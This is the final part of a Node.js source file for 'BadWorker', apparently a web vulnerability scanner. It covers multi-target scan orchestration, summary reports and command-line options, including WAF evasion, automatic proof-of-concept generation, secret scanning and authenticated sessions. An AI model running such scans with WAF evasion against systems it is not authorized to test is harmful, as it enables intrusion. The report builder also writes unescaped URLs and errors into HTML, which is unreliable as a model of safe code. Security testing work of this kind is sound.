      log(`Fatal scan error: ${error.message}`, 'red', `${icons.cross} `);
      if (this.options.verbose) console.error(error);
    }
  }
}

// ============================================================================
// MULTI-TARGET ORCHESTRATOR
// Gerencia fila de alvos com concorrência, rate limiting por domínio,
// retry com backoff exponencial, resume e relatório consolidado.
// ============================================================================

class BadWorkerQueue {
  constructor(targets, options = {}) {
    this.targets     = [...new Set(targets.map(t => t.trim()).filter(Boolean))];
    this.options     = options;
    this.concurrency = options.concurrency  || 2;
    this.rateLimit   = options.rateLimit    || 10;   // max scans/min por domínio base
    this.delay       = options.delay        || 1500; // ms entre inícios de scan
    this.maxRetries  = options.maxRetries   || 2;
    this.baseDir     = options.outputDir    || './bad-worker-results';
    this.resume      = options.resume       || false;

    // Estado da fila
    this.queue    = [];   // { url, status, retries, result, error, startedAt, finishedAt }
    this.running  = 0;
    this.done     = 0;
    this.failed   = 0;

    // Rate limiting: Map<baseDomain, number[]> de timestamps de início
    this.domainTimestamps = new Map();

    // Arquivo de estado para --resume
    this.stateFile = join(this.baseDir, '.queue-state.json');
  }

  // ── Helpers ────────────────────────────────────────────────────────────────

  _baseDomain(url) {
    try {
      const host = new URL(url).hostname;
      const parts = host.split('.');
      return parts.length > 2 ? parts.slice(-2).join('.') : host;
    } catch { return url; }
  }

  _slugify(url) {
    try {
      const u = new URL(url);
      return (u.hostname + u.pathname)
        .replace(/[^a-zA-Z0-9_\-]/g, '_')
        .replace(/__+/g, '_')
        .replace(/^_|_$/g, '')
        .substring(0, 80);
    } catch { return url.replace(/[^a-zA-Z0-9]/g, '_').substring(0, 80); }
  }

  _sleep(ms) { return new Promise(r => setTimeout(r, ms)); }

  // ── Rate limiter por domínio ───────────────────────────────────────────────
  // Bloqueia até que o domínio base tenha menos de rateLimit scans no último minuto.
  async _waitForRateLimit(url) {
    const domain = this._baseDomain(url);
    const now    = () => Date.now();
    const window = 60_000; // 1 minuto

    while (true) {
      const timestamps = (this.domainTimestamps.get(domain) || [])
        .filter(t => now() - t < window);
      this.domainTimestamps.set(domain, timestamps);

      if (timestamps.length < this.rateLimit) {
        timestamps.push(now());
        this.domainTimestamps.set(domain, timestamps);
        return;
      }

      // Calcula quanto falta para a janela mais antiga expirar
      const waitMs = window - (now() - timestamps[0]) + 100;
      log(`Rate limit atingido para ${domain} — aguardando ${(waitMs/1000).toFixed(1)}s`, 'yellow', `${icons.time} `);
      await this._sleep(waitMs);
    }
  }

  // ── Persistência de estado (resume) ───────────────────────────────────────
  _saveState() {
    try {
      mkdirSync(this.baseDir, { recursive: true });
      writeFileSync(this.stateFile, JSON.stringify(
        this.queue.map(({ url, status, retries, error, startedAt, finishedAt }) =>
          ({ url, status, retries, error, startedAt, finishedAt })),
        null, 2
      ));
    } catch { /* silencia — não crítico */ }
  }

  _loadState() {
    try {
      if (!existsSync(this.stateFile)) return null;
      return JSON.parse(readFileSync(this.stateFile, 'utf8'));
    } catch { return null; }
  }

  // ── Progress display ───────────────────────────────────────────────────────
  _printProgress(current, label = '') {
    const total    = this.queue.length;
    const pct      = total > 0 ? Math.round((this.done + this.failed) / total * 100) : 0;
    const filled   = Math.round(pct / 2);
    const bar      = '█'.repeat(filled) + '░'.repeat(50 - filled);
    const line     =
      `\r${colors.cyan}[${this.done + this.failed}/${total}]${colors.reset} ` +
      `[${bar}] ${pct}% ` +
      `${colors.green}✓${this.done}${colors.reset} ` +
      `${colors.red}✗${this.failed}${colors.reset} ` +
      `${colors.yellow}⏳${this.running}${colors.reset}` +
      (label ? `  ${colors.dim}${label.substring(0, 40)}${colors.reset}` : '');
    process.stdout.write(line);
    if (this.done + this.failed === total) process.stdout.write('\n');
  }

  // ── Scan individual com retry ──────────────────────────────────────────────
  async _runOne(entry) {
    const slug      = this._slugify(entry.url);
    const targetDir = join(this.baseDir, slug);

    entry.status    = 'running';
    entry.startedAt = new Date().toISOString();
    this._saveState();

    for (let attempt = 0; attempt <= this.maxRetries; attempt++) {
      if (attempt > 0) {
        const backoffMs = Math.min(2 ** attempt * 2000, 30_000);
        log(`Retry ${attempt}/${this.maxRetries} para ${entry.url} (backoff ${backoffMs}ms)`,
            'yellow', `${icons.warning} `);
        await this._sleep(backoffMs);
      }

      try {
        const scanner = new BadWorker(entry.url, {
          ...this.options,
          outputDir: targetDir,
        });

        await scanner.scan();

        entry.status     = 'done';
        entry.finishedAt = new Date().toISOString();
        entry.result     = scanner.results;
        entry.outputDir  = targetDir;
        this.done++;
        this._saveState();
        return entry;

      } catch (err) {
        entry.retries = attempt + 1;
        if (attempt === this.maxRetries) {
          entry.status     = 'failed';
          entry.error      = err.message;
          entry.finishedAt = new Date().toISOString();
          this.failed++;
          this._saveState();
          log(`FALHA definitiva: ${entry.url} — ${err.message}`, 'red', `${icons.cross} `);
          return entry;
        }
      }
    }
  }

  // ── Motor da fila (concorrência controlada) ────────────────────────────────
  async run() {
    mkdirSync(this.baseDir, { recursive: true });

    // Monta a fila
    const savedState = this.resume ? this._loadState() : null;
    this.queue = this.targets.map(url => {
      if (savedState) {
        const saved = savedState.find(s => s.url === url);
        if (saved && (saved.status === 'done' || saved.status === 'failed')) {
          if (saved.status === 'done')   this.done++;
          if (saved.status === 'failed') this.failed++;
          return { ...saved, skipped: true };
        }
      }
      return { url, status: 'queued', retries: 0, result: null, error: null };
    });

    const pending = this.queue.filter(e => !e.skipped);

    if (this.resume && this.queue.length > pending.length) {
      log(`Resume: pulando ${this.queue.length - pending.length} alvo(s) já processado(s)`,
          'cyan', `${icons.info} `);
    }

    log(`Iniciando fila: ${pending.length} alvo(s) | concorrência=${this.concurrency} | rate=${this.rateLimit}/min | delay=${this.delay}ms`,
        'bright', `${icons.rocket} `);
    console.log('');

    // Processa com concorrência P usando semáforo manual
    const semaphore = async (fn) => {
      while (this.running >= this.concurrency) await this._sleep(200);
      this.running++;
      try { return await fn(); }
      finally { this.running--; }
    };

    const tasks = pending.map((entry, idx) => async () => {
      // Bug 9 Fix: delay incremental — idx * delay garante que cada task inicie
      // após a anterior, distribuindo os inícios no tempo.
      // Antes: todos os tasks (exceto o 0) dormiam o MESMO intervalo em paralelo
      // (todos chegavam no semáforo simultaneamente aos 1500ms).
      // Agora: task[0]=0ms, task[1]=delay, task[2]=2×delay, task[3]=3×delay, etc.
      if (idx > 0) await this._sleep(idx * this.delay);
      await this._waitForRateLimit(entry.url);
      this._printProgress(idx, `scanning ${entry.url}`);
      const result = await semaphore(() => this._runOne(entry));
      this._printProgress(idx + 1, result.status === 'done' ? `✓ ${entry.url}` : `✗ ${entry.url}`);
      return result;
    });

    await Promise.all(tasks.map(t => t()));

    console.log('');
    log('═'.repeat(80), 'cyan');
    log('MULTI-TARGET SCAN CONCLUÍDO', 'bright', `${icons.stats} `);
    log('═'.repeat(80), 'cyan');

    await this._generateSummary();
  }

  // ── Relatório consolidado ──────────────────────────────────────────────────
  async _generateSummary() {
    const completed = this.queue.filter(e => e.status === 'done' && e.result);
    const failed    = this.queue.filter(e => e.status === 'failed');
    const skipped   = this.queue.filter(e => e.skipped);

    // Agrega métricas de todos os scans
    const aggregate = {
      total_targets:     this.queue.length,
      completed:         completed.length,
      failed:            failed.length,
      skipped:           skipped.length,
      total_workers:     0,
      total_taint:       0,
      total_secrets:     0,
      total_critical:    0,
      total_high:        0,
      total_medium:      0,
      total_pocs:        0,
      total_latent:      0,
      highest_risk:      'LOW',
    };

    const targetSummaries = this.queue.map(entry => {
      if (!entry.result) {
        return {
          url:     entry.url,
          status:  entry.status,
          error:   entry.error || null,
          outputDir: entry.outputDir || null,
        };
      }
      const r  = entry.result;
      const ls = r.vulnerabilities?.latent?.length || 0;
      const cs = r.vulnerabilities?.critical?.length  || 0;
      const hs = (r.vulnerabilities?.active || []).filter(v => v.severity === 'HIGH').length;
      const ms = (r.vulnerabilities?.active || []).filter(v => v.severity === 'MEDIUM').length;
      const ts = r.taint_findings?.length    || 0;
      const ss = r.secret_findings?.length   || 0;
      const ps = r.poc_files?.length         || 0;
      const ws = r.workers?.active?.length   || 0;

      aggregate.total_latent += ls;
      aggregate.total_workers  += ws;
      aggregate.total_taint    += ts;
      aggregate.total_secrets  += ss;
      aggregate.total_critical += cs;
      aggregate.total_high     += hs;
      aggregate.total_medium   += ms;
      aggregate.total_pocs     += ps;

      if (r.risk_level === 'HIGH')   aggregate.highest_risk = 'HIGH';
      else if (r.risk_level === 'MEDIUM' && aggregate.highest_risk !== 'HIGH')
        aggregate.highest_risk = 'MEDIUM';

      return {
        url:          entry.url,
        status:       entry.status,
        risk_level:   r.risk_level,
        score:        r.security_score,
        workers:      ws,
        taint:        ts,
        secrets:      ss,
        critical:     cs,
        high:         hs,
        medium:       ms,
        pocs:         ps,
        report_html:  join(entry.outputDir, 'report.html'),
        outputDir:    entry.outputDir,
        duration_ms:  r.scan_metadata?.duration_ms || null,
      };
    });

    // JSON summary
    const summaryJson = {
      generated_at: new Date().toISOString(),
      aggregate,
      targets: targetSummaries,
      failed_targets: failed.map(e => ({ url: e.url, error: e.error })),
    };

    const summaryJsonPath = join(this.baseDir, 'summary.json');
    writeFileSync(summaryJsonPath, JSON.stringify(summaryJson, null, 2));
    log(`Summary JSON: ${summaryJsonPath}`, 'green', `${icons.check} `);

    // HTML summary
    const summaryHtmlPath = join(this.baseDir, 'summary.html');
    writeFileSync(summaryHtmlPath, this._buildSummaryHtml(summaryJson));
    log(`Summary HTML: ${summaryHtmlPath}`, 'green', `${icons.check} `);

    // Terminal summary
    console.log('');
    log(`Alvos: ${aggregate.completed} ok  ${aggregate.failed} falha  ${aggregate.skipped} skip`, 'bright', `  ${icons.stats} `);
    log(`Workers detectados  : ${aggregate.total_workers}`, 'cyan',    `  ${icons.worker} `);
    log(`Taint flows         : ${aggregate.total_taint}`,   aggregate.total_taint   > 0 ? 'red'    : 'green', `  ${icons.dna} `);
    log(`Secrets detectados  : ${aggregate.total_secrets}`, aggregate.total_secrets > 0 ? 'red'    : 'green', `  ${icons.star} `);
    log(`Critical vulns      : ${aggregate.total_critical}`,aggregate.total_critical> 0 ? 'red'    : 'green', `  ${icons.bomb} `);
    log(`Achados latentes    : ${aggregate.total_latent}`,  'yellow',    `  ${icons.info} `);
    log(`PoCs gerados        : ${aggregate.total_pocs}`,    'magenta', `  ${icons.fire} `);
    log(`Risk geral          : ${aggregate.highest_risk}`,
        aggregate.highest_risk === 'HIGH' ? 'red' : aggregate.highest_risk === 'MEDIUM' ? 'yellow' : 'green',
        `  ${icons.shield} `);
    console.log('');
  }

  _buildSummaryHtml(data) {
    const { aggregate: ag, targets } = data;
    const riskColor = ag.highest_risk === 'HIGH' ? '#dc2626'
                    : ag.highest_risk === 'MEDIUM' ? '#f59e0b' : '#22c55e';

    const rows = targets.map(t => {
      const risk  = t.risk_level || (t.status === 'failed' ? 'ERROR' : 'N/A');
      const rCol  = { HIGH: '#dc2626', MEDIUM: '#f59e0b', LOW: '#22c55e',
                      ERROR: '#ef4444', 'N/A': '#475569' }[risk] || '#475569';
      const score = t.score != null ? t.score : '-';
      const link  = t.report_html
        ? `<a href="${t.report_html}" target="_blank" style="color:#38bdf8;text-decoration:none">📄 report</a>`
        : (t.error ? `<span style="color:#f87171;font-size:.75rem">${t.error.substring(0,60)}</span>` : '-');

      return `<tr>
        <td class="mono" style="color:#e2e8f0">${t.url}</td>
        <td><span style="background:${rCol}22;color:${rCol};border:1px solid ${rCol};padding:2px 8px;border-radius:4px;font-size:.72rem;font-weight:700">${risk}</span></td>
        <td style="color:#38bdf8;font-weight:700">${score}</td>
        <td style="color:#f472b6">${t.taint ?? '-'}</td>
        <td style="color:#fcd34d">${t.secrets ?? '-'}</td>
        <td style="color:#f87171">${t.critical ?? '-'}</td>
        <td style="color:#fb923c">${t.high ?? '-'}</td>
        <td>${t.workers ?? '-'}</td>
        <td style="color:#a78bfa">${t.pocs ?? '-'}</td>
        <td>${link}</td>
      </tr>`;
    }).join('');

    return `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>BadWorker v3.9.10 – Multi-Target Summary</title>
<style>
  *{box-sizing:border-box;margin:0;padding:0}
  body{font-family:'Segoe UI',system-ui,sans-serif;background:#0f172a;color:#e2e8f0;padding:24px}
  h1{font-size:1.5rem;font-weight:700;color:#38bdf8;margin-bottom:4px}
  .meta{color:#64748b;font-size:.82rem;margin-bottom:24px}
  .risk-box{display:inline-flex;align-items:center;gap:14px;background:#1e293b;border:1px solid #334155;border-radius:10px;padding:14px 22px;margin-bottom:28px}
  .risk-num{font-size:2.2rem;font-weight:800;color:${riskColor}}
  .risk-lbl{font-size:.8rem;color:#94a3b8}
  .stat-grid{display:grid;grid-template-columns:repeat(auto-fit,minmax(120px,1fr));gap:10px;margin-bottom:28px}
  .stat{background:#1e293b;border:1px solid #334155;border-radius:8px;padding:12px;text-align:center}
  .stat-num{font-size:1.6rem;font-weight:800;color:#38bdf8}
  .stat-lbl{font-size:.72rem;color:#64748b;margin-top:2px}
  h2{font-size:.95rem;font-weight:600;color:#94a3b8;text-transform:uppercase;letter-spacing:.06em;margin:24px 0 10px}
  table{width:100%;border-collapse:collapse;font-size:.8rem}
  th{background:#1e293b;padding:8px 10px;text-align:left;color:#64748b;font-weight:600;border-bottom:1px solid #334155}
  td{padding:8px 10px;border-bottom:1px solid #1e293b;vertical-align:middle}
  tr:hover td{background:#1e293b44}
  .mono{font-family:monospace;font-size:.75rem;word-break:break-all}
  .footer{margin-top:32px;font-size:.72rem;color:#334155;text-align:center}
</style>
</head>
<body>
<h1>🔴 BadWorker v3.9.10 – Multi-Target Summary</h1>
<p class="meta">Gerado em: ${data.generated_at} &nbsp;|&nbsp; ${ag.total_targets} alvo(s)</p>

<div class="risk-box">
  <div><div class="risk-num">${ag.highest_risk}</div><div class="risk-lbl">Highest Risk</div></div>
  <div style="width:1px;background:#334155;height:40px"></div>
  <div><div class="risk-num" style="font-size:1.4rem">${ag.completed}/${ag.total_targets}</div><div class="risk-lbl">Completed</div></div>
</div>

<div class="stat-grid">
  <div class="stat"><div class="stat-num">${ag.total_workers}</div><div class="stat-lbl">Workers</div></div>
  <div class="stat"><div class="stat-num" style="color:#f472b6">${ag.total_taint}</div><div class="stat-lbl">Taint Flows</div></div>
  <div class="stat"><div class="stat-num" style="color:#fcd34d">${ag.total_secrets}</div><div class="stat-lbl">Secrets</div></div>
  <div class="stat"><div class="stat-num" style="color:#dc2626">${ag.total_critical}</div><div class="stat-lbl">Critical</div></div>
  <div class="stat"><div class="stat-num" style="color:#f97316">${ag.total_high}</div><div class="stat-lbl">High</div></div>
  <div class="stat"><div class="stat-num" style="color:#a78bfa">${ag.total_pocs}</div><div class="stat-lbl">PoCs</div></div>
  <div class="stat"><div class="stat-num" style="color:#22c55e">${ag.completed}</div><div class="stat-lbl">Scanned</div></div>
  <div class="stat"><div class="stat-num" style="color:#ef4444">${ag.failed}</div><div class="stat-lbl">Failed</div></div>
</div>

<h2>Target Results</h2>
<table>
  <thead>
    <tr>
      <th>URL</th><th>Risk</th><th>Score</th>
      <th>Taint</th><th>Secrets</th><th>Critical</th><th>High</th>
      <th>Workers</th><th>PoCs</th><th>Report</th>
    </tr>
  </thead>
  <tbody>${rows}</tbody>
</table>

${ag.failed > 0 ? `
<h2>Failed Targets</h2>
<table>
  <thead><tr><th>URL</th><th>Error</th></tr></thead>
  <tbody>${data.failed_targets.map(f =>
    `<tr><td class="mono">${f.url}</td><td style="color:#f87171;font-size:.75rem">${f.error||''}</td></tr>`
  ).join('')}</tbody>
</table>` : ''}

<div class="footer">BadWorker Enterprise v3.9.10 – FOR AUTHORIZED SECURITY TESTING ONLY</div>
</body>
</html>`;
  }
}

// ============================================================================
// ENTRY POINT & ARGUMENT PARSING
// ============================================================================
const rawArgs = process.argv.slice(2);
const inlineTargets = rawArgs.filter(arg => !arg.startsWith('--'));

// Helper: extrai valor de --flag=valor ou --flag valor
function getArg(name) {
  const eqForm = rawArgs.find(a => a.startsWith(`--${name}=`));
  if (eqForm) return eqForm.split('=').slice(1).join('=');
  const idx = rawArgs.indexOf(`--${name}`);
  if (idx !== -1 && rawArgs[idx + 1] && !rawArgs[idx + 1].startsWith('--'))
    return rawArgs[idx + 1];
  return null;
}

function getArgInt(name, def) {
  const v = parseInt(getArg(name), 10);
  return isNaN(v) ? def : v;
}

// ── Resolve lista de alvos ──────────────────────────────────────────────────
let allTargets = [...inlineTargets];

const targetsFile = getArg('targets');
if (targetsFile) {
  try {
    const lines = readFileSync(targetsFile, 'utf8')
      .split('\n')
      .map(l => l.trim())
      .filter(l => l && !l.startsWith('#'));
    allTargets = [...allTargets, ...lines];
    log(`Targets file: ${lines.length} URL(s) carregada(s) de "${targetsFile}"`, 'cyan', `${icons.file} `);
  } catch (e) {
    log(`Erro ao ler targets file "${targetsFile}": ${e.message}`, 'red', `${icons.cross} `);
    process.exit(1);
  }
}

if (allTargets.length === 0) {
  banner();
  console.log('Usage:\n');
  console.log('  Single target:');
  console.log('    node bad-worker.js <url> [options]');
  console.log('');
  console.log('  Multiple targets (inline):');
  console.log('    node bad-worker.js https://a.com https://b.com [options]');
  console.log('');
  console.log('  Multiple targets (file, one URL per line):');
  console.log('    node bad-worker.js --targets=urls.txt [options]');
  console.log('');
  console.log('Options:');
  console.log('  --no-headless              Exibir browser (modo visual)');
  console.log('  --no-static                Pular análise estática');
  console.log('  --scan-all-scripts         Analisar todos os JS, não só bundles');
  console.log('  --no-html                  Não gerar relatório HTML');
  console.log('  --deep                     Modo deep scan');
  console.log('  --no-stealth               Desativar WAF evasion');
  console.log('  --no-poc                   Não gerar PoC HTMLs automáticos');
  console.log('  --no-secrets               Desativar Secret Scanner');
  console.log('');
  console.log('  Multi-target:');
  console.log('  --targets=<file>           Arquivo com uma URL por linha');
  console.log('  --concurrency=<n>          Browsers simultâneos (padrão: 2)');
  console.log('  --rate-limit=<n>           Max scans/min por domínio base (padrão: 10)');
  console.log('  --delay=<ms>               Delay entre inícios de scan (padrão: 1500)');
  console.log('  --max-retries=<n>          Tentativas por alvo em caso de erro (padrão: 2)');
  console.log('  --output-dir=<dir>         Diretório base de resultados (padrão: ./bad-worker-results)');
  console.log('  --resume                   Retomar fila anterior (pula alvos já processados)');
  console.log('');
  console.log('  Sessão autenticada:');
  console.log('  --cookies=<path.json>      Arquivo JSON com array de cookies');
  console.log('  --localstorage=<path.json> Arquivo JSON com objeto key:value');
  console.log('  --auth-header=<valor>      Ex: --auth-header="Bearer eyJ..."');
  console.log('');
  console.log('  Exemplos:');
  console.log('  node bad-worker.js https://alvo.com');
  console.log('  node bad-worker.js --targets=scope.txt --concurrency=3 --rate-limit=5');
  console.log('  node bad-worker.js --targets=scope.txt --resume --output-dir=./resultados');
  process.exit(0);
}

banner();

// ── Opções de sessão ────────────────────────────────────────────────────────
const sessionOpts = {};
const cookiesArg = getArg('cookies');
if (cookiesArg) {
  try { sessionOpts.cookies = JSON.parse(cookiesArg); }
  catch { sessionOpts.cookies = cookiesArg; }
}
const lsArg = getArg('localstorage');
if (lsArg) {
  try { sessionOpts.localStorageData = JSON.parse(lsArg); }
  catch { sessionOpts.localStorageData = lsArg; }
}
const authHeader = getArg('auth-header');
if (authHeader) sessionOpts.authHeader = authHeader;

// ── Opções compartilhadas por todos os scans ────────────────────────────────
const sharedScanOpts = {
  headless:       !rawArgs.includes('--no-headless'),
  staticAnalysis: !rawArgs.includes('--no-static'),
  scanAllScripts:  rawArgs.includes('--scan-all-scripts'),
  htmlReport:     !rawArgs.includes('--no-html'),
  deepScan:        rawArgs.includes('--deep'),
  stealth:        !rawArgs.includes('--no-stealth'),
  generatePoc:    !rawArgs.includes('--no-poc'),
  scanSecrets:    !rawArgs.includes('--no-secrets'),
  ...sessionOpts,
};

const baseOutputDir = getArg('output-dir') || './bad-worker-results';

// ── Despacha single ou multi-target ────────────────────────────────────────
if (allTargets.length === 1) {
  // Modo single: comportamento original, output direto no baseOutputDir
  const scanner = new BadWorker(allTargets[0], {
    ...sharedScanOpts,
    outputDir: baseOutputDir,
  });
  await scanner.scan();

} else {
  // Modo multi-target: usa o orquestrador BadWorkerQueue
  log(`Multi-target mode: ${allTargets.length} alvo(s)`, 'bright', `${icons.target} `);

  const queue = new BadWorkerQueue(allTargets, {
    ...sharedScanOpts,
    outputDir:   baseOutputDir,
    concurrency: getArgInt('concurrency', 2),
    rateLimit:   getArgInt('rate-limit', 10),
    delay:       getArgInt('delay', 1500),
    maxRetries:  getArgInt('max-retries', 2),
    resume:      rawArgs.includes('--resume'),
  });

  await queue.run();
}